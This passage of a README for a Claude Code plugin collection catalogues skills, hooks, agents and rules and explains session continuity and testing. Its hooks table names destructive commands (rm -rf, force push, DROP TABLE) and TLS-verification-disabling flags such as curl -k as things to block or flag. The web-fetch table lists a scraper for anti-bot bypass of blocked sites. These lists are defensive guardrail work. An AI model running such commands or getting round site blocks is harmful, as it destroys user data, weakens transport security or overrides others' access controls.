| [genart-ops](skills/genart-ops/) | Generative art - three.js scenes, p5.js sketches, SVG generation, GLSL shaders, procedural algorithms, colour theory |
| [threejs-ops](skills/threejs-ops/) | App/game-scale three.js - import maps + ES-module reality, GLTF pipeline (DRACO/KTX2/meshopt, gltf-transform), AnimationMixer crossfades, fixed-timestep loops, rapier/cannon-es physics, R3F + drei, InstancedMesh/LOD/disposal discipline, boids/steering actors; npm staleness verifier |
| [mapbox-ops](skills/mapbox-ops/) | Advanced Mapbox GL JS (web v3) - custom markers, thematic dataviz, 3D/terrain, cinematic camera, style composition, expressions, performance, gotchas; headless Playwright map verifier |
| [isometric-ops](skills/isometric-ops/) | Isometric asset creation end-to-end - exact projection math (true iso vs 2:1 dimetric), SVG/CSS/three.js generation, pixel-art + Blender pre-render pipelines, engine tilemaps, AI generation with ControlNet structure control, tile QA + atlas packing scripts; routes to the companion `iso-studio` (not yet published) scene composer (snap-to-grid, y-sort, blockout-to-ControlNet export) |
| [svg-brand-tint-ops](skills/svg-brand-tint-ops/) | Zero-dep in-browser SVG studio - token-driven tri-tone brand recolour (feColorMatrix/feComponentTransfer + theme-aware CSS-filter bake) and a from-scratch raster vectoriser (PNG->SVG) with a Potrace-paper geometry stage (straightness/optimal-polygon/vertex-adjust/alphamax, no GPL code) over soft-field marching squares with alpha-aware palette handling; curated Google Fonts, filter stack, dependency-free server + headless trace CLI sharing one engine |
| [unfold-admin](skills/unfold-admin/) | Django Unfold admin theme - ModelAdmin, dashboards, filters, widgets, theming |

</details>

<details>
<summary><b>Python Skills</b></summary>

| Skill | Description |
|-------|-------------|
| [python-async-ops](skills/python-async-ops/) | asyncio concurrency, aiohttp, error handling, sync/async mixing, production patterns |
| [python-cli-ops](skills/python-cli-ops/) | Click/Typer/argparse CLIs, stream handling, packaging |
| [python-database-ops](skills/python-database-ops/) | SQLAlchemy async, connection pooling, transactions |
| [python-fastapi-ops](skills/python-fastapi-ops/) | FastAPI dependency injection, background tasks, Pydantic |
| [python-observability-ops](skills/python-observability-ops/) | Structured logging, tracing, metrics for Python services |
| [python-pytest-ops](skills/python-pytest-ops/) | pytest fixtures, parametrization, property-based testing |
| [python-typing-ops](skills/python-typing-ops/) | Advanced generics, type narrowing, runtime validation |

</details>

<details>
<summary><b>Data & API Skills</b></summary>

| Skill | Description |
|-------|-------------|
| [api-design-ops](skills/api-design-ops/) | REST, gRPC, GraphQL design patterns, versioning, auth, rate limiting |
| [rest-ops](skills/rest-ops/) | HTTP methods, status codes, REST quick reference |
| [sql-ops](skills/sql-ops/) | CTEs, window functions, JOIN patterns, indexing |
| [postgres-ops](skills/postgres-ops/) | PostgreSQL operations, optimization, schema design, replication, monitoring |
| [sqlite-ops](skills/sqlite-ops/) | Engine-agnostic SQLite: query plans, covering indexes, WAL/locking, schema, FTS5/JSON, hosts (Python, node:sqlite, better-sqlite3, Bun, D1, libSQL) |
| [claude-api-ops](skills/claude-api-ops/) | Build on Claude - Messages API, tool use, prompt caching, structured outputs, batches, Agent SDK |
| [mcp-ops](skills/mcp-ops/) | MCP server development, FastMCP, transports, tool design, testing |

</details>

<details>
<summary><b>Infrastructure Skills</b></summary>

| Skill | Description |
|-------|-------------|
| [docker-ops](skills/docker-ops/) | Docker on your machine and in your repo - Dockerfiles, Compose, BuildKit, image supply chain, and the engine underneath (Docker Desktop, OrbStack, Colima, Podman, Rancher): contexts, ports, disk reclaim. Ships a repo auditor, a read-only machine doctor and an image-tag checker |
| [ddev-ops](skills/ddev-ops/) | DDEV local environments - version pinning, `config.local.yaml` and `.env` files, snapshots and sanitised pulls, Mutagen/WSL2, add-ons, Xdebug, troubleshooting, plus a `.ddev/` landmine auditor |
| [ci-cd-ops](skills/ci-cd-ops/) | GitHub Actions, release automation, testing pipelines |
| [sandbox-ops](skills/sandbox-ops/) | Hosted cloud sandboxes without leaked boxes, lost work or leaked keys - boat.dev in depth (agent lanes, one-time GitHub Actions runners, heavy-job offload, Docker/DDEV on a box, cost and start limits, golden snapshots), plus cards for E2B, Modal, Vercel Sandbox, Daytona and Fly Machines: lifetime traps, one key per process, delete-and-confirm, residency. Ships a per-provider docs facts verifier and a read-only deletion confirmer. Formerly boat-ops |
| [kubernetes-ops](skills/kubernetes-ops/) | Kubernetes and Helm 4 - manifests, probes, Pod Security Standards, Gateway API and the move off retired ingress-nginx, safe kubectl; ECS choice notes |
| [nginx-ops](skills/nginx-ops/) | Nginx reverse proxy, SSL/TLS, load balancing, performance tuning |
| [cloudflare-ops](skills/cloudflare-ops/) | Cloudflare Workers/Pages - wrangler (deploy, jsonc config), bindings (KV/D1/R2/DO/Queues/AI), edge deploy + CI |
| [auth-ops](skills/auth-ops/) | JWT, OAuth2, sessions, RBAC/ABAC, passkeys, MFA |
| [monitoring-ops](skills/monitoring-ops/) | Prometheus, Grafana, OpenTelemetry, structured logging, alerting |
| [sentry-ops](skills/sentry-ops/) | Sentry error reporting that sends only what you decided - SDK choice by runtime (Workers, Astro, Node, browser), the v11 privacy change (`sendDefaultPii` is gone, unset `dataCollection` collects everything), DSN vs auth token, source maps as their own decision; a tested `beforeSend` scrubber, a loopback envelope sink for proving a setup without sending traffic, staleness verifier |
| [debug-ops](skills/debug-ops/) | Systematic debugging, language-specific debuggers, common scenarios |
| [perf-ops](skills/perf-ops/) | Performance profiling - CPU, memory, bundle analysis, load testing, flamegraphs |
| [web-perf-ops](skills/web-perf-ops/) | Frontend page speed - Core Web Vitals (LCP/INP/CLS) field-vs-lab method, report triage script, image/font/JS/CSS/caching fixes, Lighthouse CI budgets, Craft CMS levers, threshold staleness verifier |
| [terraform-ops](skills/terraform-ops/) | Terraform/OpenTofu IaC - state management, module patterns, OIDC CI/CD, drift detection, secrets |
| [supply-chain-defense](skills/supply-chain-defense/) | Behavioural-first dependency security - Socket.dev (free CLI + depscore MCP), exposure-check (IOC match across npm/pnpm/yarn/bun/PyPI/Composer/Cargo/Go/RubyGems + extensions), integrity-audit (worm persistence), scan-extensions, install/manifest hooks |
| [prompt-injection-defense](skills/prompt-injection-defense/) | Instruction-integrity defense - hidden Unicode scanning (bidi/Trojan Source, tag-block smuggling, zero-width), content sanitization, trust-boundary doctrine |
| [ca-trust-ops](skills/ca-trust-ops/) | CA distrust checks - a read-only checker (macOS, Linux, WSL, Windows) that probes curl, git, Python, Node and the Windows store against a compromised CA's test hosts, matches CA bundles by key, and never reads a failed connection as safe; incident packs (eMudhra, October 2026) and the procedure to add one |
| [security-ops](skills/security-ops/) | Reactive security auditing - 3 parallel agents (dependency CVEs, SAST patterns, auth/config review) consolidated into OWASP-mapped report; PHP 8, Twig and Craft CMS references (CSRF, allowAnonymous, devMode, GraphQL, uploads, advisories, DDEV drift) |
| [portless-ops](skills/portless-ops/) | Local-dev HTTPS proxy operations for Vercel Labs' portless - TLD selection, supervisor pairing, Windows gotchas |
| [process-compose-ops](skills/process-compose-ops/) | Process Compose supervisor operations - YAML schema, readiness probes, dependency patterns, boot persistence |
| [pypi-ops](skills/pypi-ops/) | PyPI publishing - OIDC Trusted Publishing + PEP 740 attestations, the pending-publisher first-publish fix (`invalid-publisher`), preflight/diagnose/pin-verifier scripts, hardened `publish.yml`, uv & twine local paths |

</details>

<details>
<summary><b>Workstation & Network Diagnostics</b></summary>

| Skill | Description |
|-------|-------------|
| [windows-ops](skills/windows-ops/) | Windows workstation diagnostics - health audit, crash and process triage, drive mapping, dying-drive recovery, and WSL 2 from the Windows side (`.wslconfig`, networking modes, growing disks) |
| [mac-ops](skills/mac-ops/) | macOS workstation diagnostics - TCC privacy permissions, wake reasons, Spotlight, APFS storage pressure |
| [net-ops](skills/net-ops/) | Cross-platform network troubleshooting - layered ladder from link to app, IPv6 classifier, DoH detection, MTU/PMTU |
| [asus-router-ops](skills/asus-router-ops/) | Asus / Asuswrt-Merlin routers - hardening, WireGuard/OpenVPN, segmentation, DNS privacy, JFFS scripting |

</details>

<details>
<summary><b>CLI Tool Skills</b></summary>

| Skill | Description |
|-------|-------------|
| [file-search](skills/file-search/) | Find files with fd, search code with rg, select with fzf |
| [find-replace](skills/find-replace/) | Modern find-and-replace with sd |
| [code-stats](skills/code-stats/) | Analyze codebase with tokei and difft |
| [data-processing](skills/data-processing/) | Process JSON with jq, YAML/TOML with yq |
| [markitdown](skills/markitdown/) | Convert PDF, Word, Excel, PowerPoint, images to markdown |
| [ffmpeg-ops](skills/ffmpeg-ops/) | ffmpeg/ffprobe operations - probe-first cookbook (transcode, cut/concat, GIF, subtitles, HLS), --doctor triage with fix commands, EDL-driven editing, STT/Whisper prep, VMAF quality gates, chapter authoring, target-size compression, scrub-preview sprites, hw-encoder verification, and a full grading wing: ~40-look recipe catalog, 32 parametric LUTs (mono/duo/tritone tone maps), Hald-CLUT extraction, scope-matching doctrine. 11 protocol scripts, 19 references, 107-assertion suite |
| [ytdlp-ops](skills/ytdlp-ops/) | yt-dlp acquisition layer feeding ffmpeg-ops - format selection that avoids transcodes (-S sort), clip-at-download sections, STT audio extraction, archive-driven channel syncs, cookies/auth, SponsorBlock, failure triage (nsig = outdated). Staleness verifier wired into CI + freshness |
| [structural-search](skills/structural-search/) | Search code by AST structure with ast-grep |
| [log-ops](skills/log-ops/) | Log analysis, JSONL processing, cross-log correlation, timeline reconstruction |
| [leveldb-ops](skills/leveldb-ops/) | Read Chromium/Electron LevelDB stores (Local Storage, IndexedDB) - app-state forensics |

</details>

<details>
<summary><b>Workflow Skills</b></summary>

| Skill | Description |
|-------|-------------|
| [tool-discovery](skills/tool-discovery/) | Recommend agents and skills for any task |
| [git-ops](skills/git-ops/) | Git orchestrator - commits, PRs, releases, changelog. Routes to background Sonnet agent. |
| [github-ops](skills/github-ops/) | GitHub remote ops - repo create/metadata/topics, releases + README 'Recent Updates' enforcement, issue/PR management (preview-before-send), and read-only security-posture audit + scored repo-scorecard (single repo or whole `--org`) |
| [push-preflight](skills/push-preflight/) | Pre-push preflight - gitleaks + regex secret scan of the pushed commits, forbidden-file check, no bypass |
| [parallel-ops](skills/parallel-ops/) | Router for parallel/recurring agent work - decision table over fleet-ops, fleet-worker, fleetflow (own repo), loop-ops, iterate, spawn |
| [fleet-ops](skills/fleet-ops/) | Landing discipline for parallel work - sequential test-gated landing queue, pre-land scrub, auto-rebase, revert, `fleet prune`, and the post-wave `fleet sweep` (landed-by-content, competing lanes, leftovers, sessions to archive) |
| [fleet-worker](skills/fleet-worker/) | Delegate tasks to cheap headless GLM (or any Anthropic-compatible) workers - per-task git worktree + isolated config, result gating, fan-out that hands winning branches to fleet-ops landing |
| [summon](skills/summon/) | Claude Desktop session toolbox - cross-account transfer, recovery picker, cwd rebind, store doctor |
| [doc-scanner](skills/doc-scanner/) | Scan and synthesize project documentation |
| [repo-doctor](skills/repo-doctor/) | Audit any repo against the agentic-quality doctrine - entry docs, comment contracts, structure, enforcement gates, doc-pairing (scorer with --json + CI --strict) - and create, audit, upgrade and org-survey AGENTS.md: sourced deep scan with git-history landmine questions, nesting advice and gate detection, scaffold (root, nested `--dir`, `--architecture`), `audit --diff` patch over every entry doc, per-tool `explain`, read-only `survey --org`; protocol, owner-interview, comment-doctrine and monorepo-structure references |
| [adr-ops](skills/adr-ops/) | Architecture Decision Records - when-to-write, canonical format, supersession lifecycle, scaffold/index/lint tools |
| [okf-ops](skills/okf-ops/) | Open Knowledge Format - assess a doc repo's frontmatter-readiness, validate a bundle for conformance, decide per-repo adoption |
| [project-planner](skills/project-planner/) | Track stale plans, suggest session commands |
| [python-env](skills/python-env/) | Fast Python environment management with uv |
| [task-runner](skills/task-runner/) | Run project commands with just |
| [screenshot](skills/screenshot/) | Find and display recent screenshots from common screenshot directories |
| [linear-ops](skills/linear-ops/) | Operate Linear over its MCP server or GraphQL API, and coordinate agents in it - empty results that are really bad filters, bounded reads and query cost, the write gate (merges, PR-closing cancels, billed delegation), every MCP tool's parameters, schema-validated GraphQL recipes, per-object restore paths and the retention trap, magic words, webhooks and OAuth, and how to claim, hand off, ask, decide, report and close as an agent, and running Linear for many agents and people (own agent key, one writer, claim lock, comment detection); `linear-gql.py` client with no-token schema validation, `scan-magic-words.py` PR text checker, `watch-comments.py` zero-model comment watcher, a standing-rules template, staleness verifier |
| [pigeon](skills/pigeon/) | Inter-session pmail - send/receive messages between Claude Code sessions across projects. SQLite-backed (`~/.claude/pmail.db`), git-rooted project identity, threading, attachments, broadcast, search. Hook-driven notifications. Per-project disable. |

</details>

<details>
<summary><b>Development Skills</b></summary>

| Skill | Description |
|-------|-------------|
| [auto-skill](skills/auto-skill/) | Automatically detect skill-worthy workflows and create reusable skills. Stop hook suggests after complex sessions (8+ mutating ops across 4+ tool types). Agent Skills spec compliant with quality gates and duplicate detection. Toggle with `/auto-skill on/off`. |
| [skill-creator](skills/skill-creator/) | Guide for creating effective skills with specialized knowledge, workflows, and tool integrations. |
| [explain](skills/explain/) | Deep explanation of complex code, files, or concepts. Routes to expert agents. |
| [spawn](skills/spawn/) | Generate PhD-level expert agent prompts for Claude Code. |
| [atomise](skills/atomise/) | Atom of Thoughts reasoning - decompose problems into atomic units. |
| [setperms](skills/setperms/) | Set tool permissions and CLI preferences in .claude/ directory. |
| [introspect](skills/introspect/) | Analyze previous session logs without consuming current context. |
| [review](skills/review/) | Code review with semantic diffs, expert routing, and auto-TaskCreate. |
| [techdebt](skills/techdebt/) | Technical debt detection using parallel subagents. |
| [migrate-ops](skills/migrate-ops/) | Framework/language migration patterns, version upgrades, codemods |
| [frontend-upgrade-ops](skills/frontend-upgrade-ops/) | Server-rendered (Craft/Twig) front-end upgrades - Laravel Mix/Webpack to Vite via craft-vite (DDEV dev server, HMR, Twig asset tags, legacy builds), Vue 2 to Vue 3 via `@vue/compat`, Vuex to Pinia, Vue islands in Twig, and a migrate-or-replace-with-Alpine decision table; staleness verifier with npm + Packagist + peer-range checks |
| [package-manager-ops](skills/package-manager-ops/) | Day-to-day npm, Yarn, pnpm, Bun and Composer - one lockfile (and how to pick when there are two), frozen installs for CI and deploy, Node and PHP pins that agree with DDEV, pinned npx and no native CLIs through it, ERESOLVE, blocked dependency install scripts, registries and auth, caches, and exits from Bower, node-sass, Yarn 1 and end-of-life PHP; `pm-audit` repo scanner (30 finding ids, 48 fixture cases; reads CI, Dockerfiles and deploy hooks too) and a live Node/PHP/manager facts verifier |
| [refactor-ops](skills/refactor-ops/) | Safe refactoring patterns, code smell detection, test-driven methodology |
| [scaffold](skills/scaffold/) | Project scaffolding - generate boilerplate for APIs, web apps, CLIs, monorepos |
| [iterate](skills/iterate/) | Autonomous improvement loop - modify, measure, keep or discard, repeat. Inspired by Karpathy's autoresearch. |
| [moonshot](skills/moonshot/) | A target set absurdly high on purpose (100x faster, half the code) so structure has to change: measured metric, an oracle proved able to fail, approaches ordered by ceiling, a plateau rule, pauses for trade-offs. Presets `warp` and `halve`; climbs each approach with iterate. |
| [fineprint](skills/fineprint/) | Find the rules a codebase relies on but never states, label how strongly each was checked (proven, exhaustive, bounded, sampled, counterexample, unchecked), and lock in the true ones. |
| [statecraft](skills/statecraft/) | Hidden state machines in flags, statuses and retries, modelled and checked across every ordering by a bundled exhaustive checker: shortest counterexample, and a bounded search is never reported as holding. |
| [hindsight](skills/hindsight/) | Past bug fixes turned into property tests, each proved against history: `verify-history.py` shows the test fails without the fix and passes with it. |
| [loop-ops](skills/loop-ops/) | Outer-loop design discipline - the orchestration layer above `iterate`: risk-tier ladder (L1 report → L2 assisted → L3 unattended) mapped onto Claude Code's permission model, STATE/run-log/budget spine, a 13-pattern morphology (cadence/event/goal × L1–L3 × cloud/local), multi-loop coordination, kill switch. Composes iterate/fleet-worker/fleet-ops/native-loop. loop-scaffold/loop-check/loop-estimate scripts. |
| [test-engineering](skills/test-engineering/) | Tests that earn their CI seconds: design, write and audit tests proved able to fail (mutation harness), prune what catches nothing, find tests that copy the code, run only what a change touched, offload and parallelise within machine limits, and a CI time-budget ratchet. |
| [deadweight](skills/deadweight/) | Find and prove the dead weight in what an agent loads: inventory by load class with a byte-budget ratchet and dead-reference scan, a checked ledger of every claim (stale, restated, enforceable, safety...), and a pre-registered ablation eval sized before it is paid for. |
| [evals-ops](skills/evals-ops/) | Evals for LLM/agent systems - outcome vs step vs trajectory scoring, golden-set construction and freeze discipline, LLM-as-a-judge bias control and Cohen-kappa calibration, adversarial refuters, blocking-vs-advisory CI gates, cost/latency attribution. McNemar paired-significance testing, RAG retrieval eval, annotation workflow, and hillclimbing discipline (pairs with `iterate`). judge-calibration/goldenset-audit/eval-baseline scripts plus golden-set, rubric, runner and CI-gate templates. |
| [claude-code-ops](skills/claude-code-ops/) | Claude Code internals - full hook event catalog, skill frontmatter spec, headless/CLI reference, extension debugging |
| [playwright-ops](skills/playwright-ops/) | Playwright e2e testing - selector hierarchy, fixtures, network mocking, CI sharding, flake hunting |

</details>

### Commands, hooks, styles, agents and rules

<details>
<summary><b>Commands</b></summary>

| Command | Description |
|---------|-------------|
| [sync](commands/sync.md) | Session bootstrap - restore tasks, plan, git/PR context. Suggests `--resume` and `--from-pr`. |
| [save](commands/save.md) | Persist tasks, plan, git/PR context, and session summary to native memory. |
| [testgen](commands/testgen.md) | One-release alias for `/test-engineering write`. |
| [conduct](commands/conduct.md) | Coordinator pass over a wave of child sessions: review each READY lane's diff, land them one at a time through `fleet queue`, report what would be pushed, then sweep and archive. |

</details>

<details>
<summary><b>Hooks</b></summary>

| Hook | Type | Description |
|------|------|-------------|
| [pre-commit-lint.sh](hooks/pre-commit-lint.sh) | PreToolUse | Auto-lint staged files before commit (JS/TS, Python, Go, Rust, PHP) |
| [post-edit-format.sh](hooks/post-edit-format.sh) | PostToolUse | Auto-format files after Write/Edit (Prettier, Ruff, gofmt, rustfmt) |
| [dangerous-cmd-warn.sh](hooks/dangerous-cmd-warn.sh) | PreToolUse | Block destructive commands (force push, rm -rf, DROP TABLE) |
| [enforce-uv.sh](hooks/enforce-uv.sh) | PreToolUse | Enforce uv over pip/bare tools in uv projects (`pip install` → `uv add`, bare `pytest`/`ruff` → `uv run`) |
| [pre-install-scan.sh](hooks/pre-install-scan.sh) | PreToolUse | Advisory on dependency installs (npm/pnpm/yarn/bun/pip/uv/poetry/composer/gem/cargo, incl. `composer update`) - route through Socket, respect cooldown; `SUPPLY_CHAIN_BLOCK=1` for a hard gate |
| [manifest-dep-scan.sh](hooks/manifest-dep-scan.sh) | PostToolUse | Advisory when the agent edits a dependency manifest (package.json/requirements/composer.json/Cargo.toml/go.mod/Gemfile) - depscore + cooldown the added package; silent on version bumps |
| [pre-tls-verify-ask.sh](hooks/pre-tls-verify-ask.sh) | PreToolUse | Ask before a command turns TLS certificate verification off (`curl -k`, `NODE_TLS_REJECT_UNAUTHORIZED=0`, `git -c http.sslVerify=false`, `strict-ssl false`, `--trusted-host`, `-SkipCertificateCheck`); asks, never denies, since a self-signed certificate on a local dev host is the one legitimate case |
| [post-tls-verify-scan.sh](hooks/post-tls-verify-scan.sh) | PostToolUse | Advisory when an edit turns verification off in code or config (`verify=False`, `rejectUnauthorized: false`, Guzzle `'verify' => false`, `InsecureSkipVerify`, trust-all Java/.NET, committed `.npmrc strict-ssl=false`); skips prose files |
| [check-mail.sh](hooks/check-mail.sh) | PreToolUse | Deliver unread pmail (no cooldown, one stat when nothing is new); each session is told once and never about its own sent mail |
| [session-start-unicode-scan.sh](hooks/session-start-unicode-scan.sh) | SessionStart | One-shot hidden-Unicode scan of project instruction files at boot (silent on clean; says so when a file could not be scanned) |
| [pre-commit-unicode-scan.sh](hooks/pre-commit-unicode-scan.sh) | Git pre-commit | Block commits that add critical hidden Unicode (bidi, tag-block) to instruction files - scans the staged copy, and blocks one it cannot scan |
| [config-change-guard.sh](hooks/config-change-guard.sh) | ConfigChange | Scan changed Claude settings files for worm-persistence IOCs the moment they're edited (advisory; `SUPPLY_CHAIN_BLOCK=1` to deny) |
| [worktree-guard.sh](hooks/worktree-guard.sh) | PreToolUse | Warn on commands that touch other sessions' `.claude/worktrees/` (rm, worktree remove/prune, sweeping `git add -A`, double-force `git clean -ff`); `WORKTREE_GUARD_BLOCK=1` to deny |
| [pre-write-peer-guard.sh](hooks/pre-write-peer-guard.sh) | PreToolUse | Mid-session peer-writer guard — warn before writing a file a live peer session in the same checkout just modified (collisions happen during a session, not only at boot); pairs with session-touched-ledger.sh |
| [session-touched-ledger.sh](hooks/session-touched-ledger.sh) | PostToolUse | Record files this session has written so the peer-writer guard can tell own edits from a peer's (silent, never blocks) |
| [tool-loop-guard.sh](hooks/tool-loop-guard.sh) | PreToolUse + PostToolUse(+Failure) | Repetition guard (Factory Droid's loop rule): the 3rd identical tool call in a row with the same result gets a nudge, the 6th is denied; a poll whose output changes never counts. Opt-in |

</details>

<details>
<summary><b>Output styles</b></summary>

| Style | Personality | Best For |
|-------|-------------|----------|
| [Vesper](output-styles/vesper.md) | Sophisticated British wit, intellectual depth | General development work |
| [Spartan](output-styles/spartan.md) | Minimal, bullet-points only | Quick tasks, CI output |
| [Mentor](output-styles/mentor.md) | Patient, educational | Learning, onboarding |
| [Executive](output-styles/executive.md) | High-level summaries | Non-technical stakeholders |
| [Pair](output-styles/pair.md) | Thinks out loud, explores together | Collaborative problem-solving |
| [Atlas](output-styles/atlas.md) | Strategic advisor, systems thinking | Architecture, planning |
| [Coach](output-styles/coach.md) | Celebrates wins, pushes to level up | Momentum, motivation |
| [Harbour](output-styles/harbour.md) | Warm, steady, calm in the storm | Complex or stressful tasks |
| [Meridian](output-styles/meridian.md) | Chief of staff, anticipatory | Project coordination |
| [Noir](output-styles/noir.md) | Hard-boiled detective, Chandler meets SRE | Debugging, investigations |
| [Roast](output-styles/roast.md) | Brutally honest friend | Code review, improvement |
| [Sage](output-styles/sage.md) | Thoughtful, measured, precise | Post-mortems, analysis |
| [Scout](output-styles/scout.md) | Curious, lateral, challenges assumptions | Design, problem reframing |

</details>

<details>
<summary><b>Agents, and why there are only three</b></summary>

> **Skills-first (v3.0):** language/framework expert agents (python-expert, react-expert, etc.) were
> deprecated in favour of their `-ops` skill twins — unique agent content was folded into the skills.
>
> **Why, per Anthropic's guidance:** skills and subagents solve different problems. A subagent's value is
> *context isolation* — it runs in a separate context window so a large, noisy investigation returns only its
> distilled result to the main thread. Skills are the home for *knowledge*: thanks to progressive disclosure
> they cost ~100 tokens (name + description) until they're relevant, then load their body and references on
> demand. A `python-expert` agent that only carried Python knowledge used none of the isolation benefit — it
> was a knowledge container paying a dispatch cost, and it duplicated the `python-*-ops` skills (5 of the 11
> retired agents had *no* content their skill twin lacked). Knowledge belongs in skills; subagents are reserved
> for delegation that needs its own context or model.
>
> Delegation stays where it earns its keep: dispatching skills (review, test-engineering, perf-ops, security-ops,
> explain) still route to `general-purpose` agents — but those agents now *preload the relevant skill* for
> their knowledge. Subagent = the isolation mechanism, skill = the knowledge it loads. The agents below remain
> because they have no skill twin (a distinct capability, or — like git-agent — a real background-worker role
> that uses the isolation boundary).
>
> The end state is clean: **every domain-knowledge agent is now a skill**, and the only agents left are the
> four whose value *is* the isolation mechanism — git-agent (a background worker), firecrawl-expert (large
> noisy scrapes), project-organizer (bulk filesystem restructure), and test-review-agent (a blind,
> read-only test reviewer whose verdicts are only worth having because it cannot run or edit anything).
>
> Sources: [Agent Skills](https://code.claude.com/docs/en/skills) — progressive disclosure and on-demand
> loading; [Subagents](https://code.claude.com/docs/en/sub-agents) — a separate context window for delegated work.

| Agent | Description |
|-------|-------------|
| [firecrawl-expert](agents/firecrawl-expert.md) | Web scraping, crawling, parallel fetching, structured extraction |
| [git-agent](agents/git-agent.md) | Background git operations - commits, PRs, releases (Sonnet) |
| [project-organizer](agents/project-organizer.md) | Reorganize directory structures, cleanup |
| [test-review-agent](agents/test-review-agent.md) | Blind, read-only test-suite review for test-engineering: slop, and behaviours no test would catch |

</details>

<details>
<summary><b>Rules</b></summary>

| Rule | Description |
|------|-------------|
| [cli-tools.md](rules/cli-tools.md) | Modern CLI tool preferences (fd, rg, eza, bat, etc.) |
| [commit-style.md](rules/commit-style.md) | Conventional commits format and examples |
| [naming-conventions.md](rules/naming-conventions.md) | Component naming patterns for agents, skills, commands |
| [prompt-injection.md](rules/prompt-injection.md) | Instruction-integrity defense - scan-on-entry, sanitize-on-ingest, hidden-Unicode hygiene |
| [skill-agent-updates.md](rules/skill-agent-updates.md) | Mandatory docs check before creating/updating skills or agents |
| [supply-chain.md](rules/supply-chain.md) | Behavioural-first dependency hygiene - scan before adding, day-zero cooldown, OIDC audit, persistence-hook awareness |
| [worktree-boundaries.md](rules/worktree-boundaries.md) | Never touch other sessions' worktrees - no rm -rf, no git add -A sweeping gitlinks |
| [loop-engineering.md](rules/loop-engineering.md) | Graduated-autonomy discipline for scheduled/autonomous agent loops - L1→L2→L3, scheduler-not-session, escalation gate, kill switch + budget; companion to loop-ops |
| [agentic-quality.md](rules/agentic-quality.md) | Code, comments, and structure that survive the session - cold-agent test, comment doctrine (contract blocks, WHY-only, guard comments), entry-doc standard, file-size discipline, test doctrine (seen failing, named for the bug, boundary-first, no coverage targets), docs indexing + pairing; companion to repo-doctor |
| [deploy-gating.md](rules/deploy-gating.md) | Child sessions never deploy - background agents, chips, headless runs and CI-autofix loops build, test and commit, then stop at the deploy boundary; a merge to an auto-deploying branch counts as a deploy; only a live instruction in the user's own session authorises one |
| [dev-servers.md](rules/dev-servers.md) | Never start local dev servers ad-hoc - register them under a supervised stack (e.g. process-compose + portless) with a port registry; generic template - concrete values live in a private CLAUDE.md; companion to process-compose-ops/portless-ops |
| [modern-tools.md](rules/modern-tools.md) | Which-tool enforcement when generating commands - default modern (uv, fd, rg, sd), footnote legacy; companion to cli-tools.md |
| [public-posts.md](rules/public-posts.md) | Preview-before-send for public surfaces - quote the verbatim draft and wait for explicit approval before gh comments, PRs, or any external post |
| [release-review.md](rules/release-review.md) | Never auto-publish GitHub releases - push commit+tag, stop, surface the diff for human review before gh release create |
| [shell-preference.md](rules/shell-preference.md) | Speak the user's shell, never assume bash - shell-detection signals plus a worked PowerShell 5.1 example with the bash-to-PowerShell translation table |

</details>

<details>
<summary><b>CLI toolkit and web-fetch hierarchy</b></summary>

| Resource | Description |
|----------|-------------|
| [tools/](tools/) | Modern CLI toolkit - token-efficient replacements for legacy commands |
| [hooks/](hooks/) | Hook examples for pre/post execution automation |

#### Web Fetching Hierarchy

When fetching web content, tools are used in this order:

| Priority | Tool | When to Use |
|----------|------|-------------|
| 1 | `WebFetch` | First attempt - fast, built-in |
| 2 | `r.jina.ai/URL` | JS-rendered pages, PDFs, cleaner extraction |
| 3 | `firecrawl <url>` | Anti-bot bypass, blocked sites (403, Cloudflare) |
| 4 | `firecrawl-expert` agent | Complex scraping, structured extraction |

See [tools/README.md](tools/README.md) for full documentation and install scripts.

</details>

## Session Continuity

Claude Code remembers conversation history (`--resume`), Claude-curated learnings (auto-memory) and in-session checkpoints (`/rewind`) - all machine-local, and none of it is **task state**. Tasks are session-scoped and deleted when the session ends, by design.

`/save` + `/sync` add the piece that's missing: a state file you control, in your repo - task restore, structured git/PR context, explicit handoff notes and session-ID bridging - so a session can be resumed on another machine, reviewed in a diff, or handed to a teammate. It implements the pattern from Anthropic's [Effective Harnesses for Long-Running Agents](https://www.anthropic.com/engineering/effective-harnesses-for-long-running-agents): every session makes incremental progress, then leaves structured updates.

```
/sync                              # bootstrap + restore saved state
[work]
/save "Stopped at auth module"     # writes .claude/session-cache.json + MEMORY.md
/save --pause                      # clean stop: local wip commit + resume note, nothing pushed
```

Use all three together: `--resume` for conversation, auto-memory for learnings, `/sync` for tasks and handoff. The persistence matrix, the full workflow and the `session-cache.json` schema live in [docs/SESSION-CONTINUITY.md](docs/SESSION-CONTINUITY.md).

## Skill Architecture

All skills comply with the [Agent Skills specification](https://agentskills.io/specification) and follow a consistent structure:

```
skill-name/
├── SKILL.md              # Core workflow (< 500 lines and ~5k tokens)
├── scripts/              # Executable code (optional)
├── references/           # Documentation loaded as needed (optional)
└── assets/               # Output templates/files (optional)
```

**Progressive Loading:**
1. Metadata (name + description) - Always in context (~100 tokens)
2. SKILL.md body - Loaded when skill triggers (< 5,000 tokens; after auto-compaction Claude Code keeps only the first 5,000)
3. Bundled resources - Loaded only when Claude needs them

Skills carry the full layout by convention - a directory may sit empty until it's needed, so bundled resources always have an obvious home. In practice over 100 skills ship references and over 70 ship scripts.

See [skill-creator](skills/skill-creator/) for the complete guide.

## Structure

```
claude-mods/
├── .claude-plugin/     # Plugin metadata
├── agents/             # Expert subagents (4)
├── commands/           # Slash commands (5)
├── skills/             # Custom skills (121)
├── output-styles/      # Response personalities
├── hooks/              # Hook examples & docs
├── rules/              # Claude Code rules
├── tools/              # Modern CLI toolkit installers
├── scripts/            # Plugin install scripts
├── tests/              # Test suites + justfile
├── docs/               # Project docs
└── templates/          # Extension templates
```

## Testing & Validation

One gate covers everything, from the repo root:

```bash
just check        # frontmatter, Agent Skills spec, doc drift, public-repo check, hook contracts, every skill's own suite, e2e suites
just check-fast   # the same without the behavioural suites
```

Each gate is also a plain script, so nothing needs `just`: `bash tests/validate.sh` (frontmatter and naming), `bash tests/spec.sh` (the Agent Skills spec's own validator), `bash tests/doc-drift.sh` (counts and links in the docs match the files on disk), `bash tests/packs.sh` (every skill is in exactly one pack), `bash tests/agnostic.sh` (no personal paths in a public repo), `bash tests/hooks.sh` (hook contracts), `bash tests/run-skill-tests.sh` (every `skills/*/tests/run.sh`). On Windows, `powershell tests/validate.ps1` covers frontmatter. The plugin manifests are checked with Claude Code's own `claude plugin validate` via `tests/plugin-validate.sh`.

## Updating

```bash
git pull
```

Then re-run the install script to update your global Claude configuration.

## Performance Tips

### MCP Tool Search

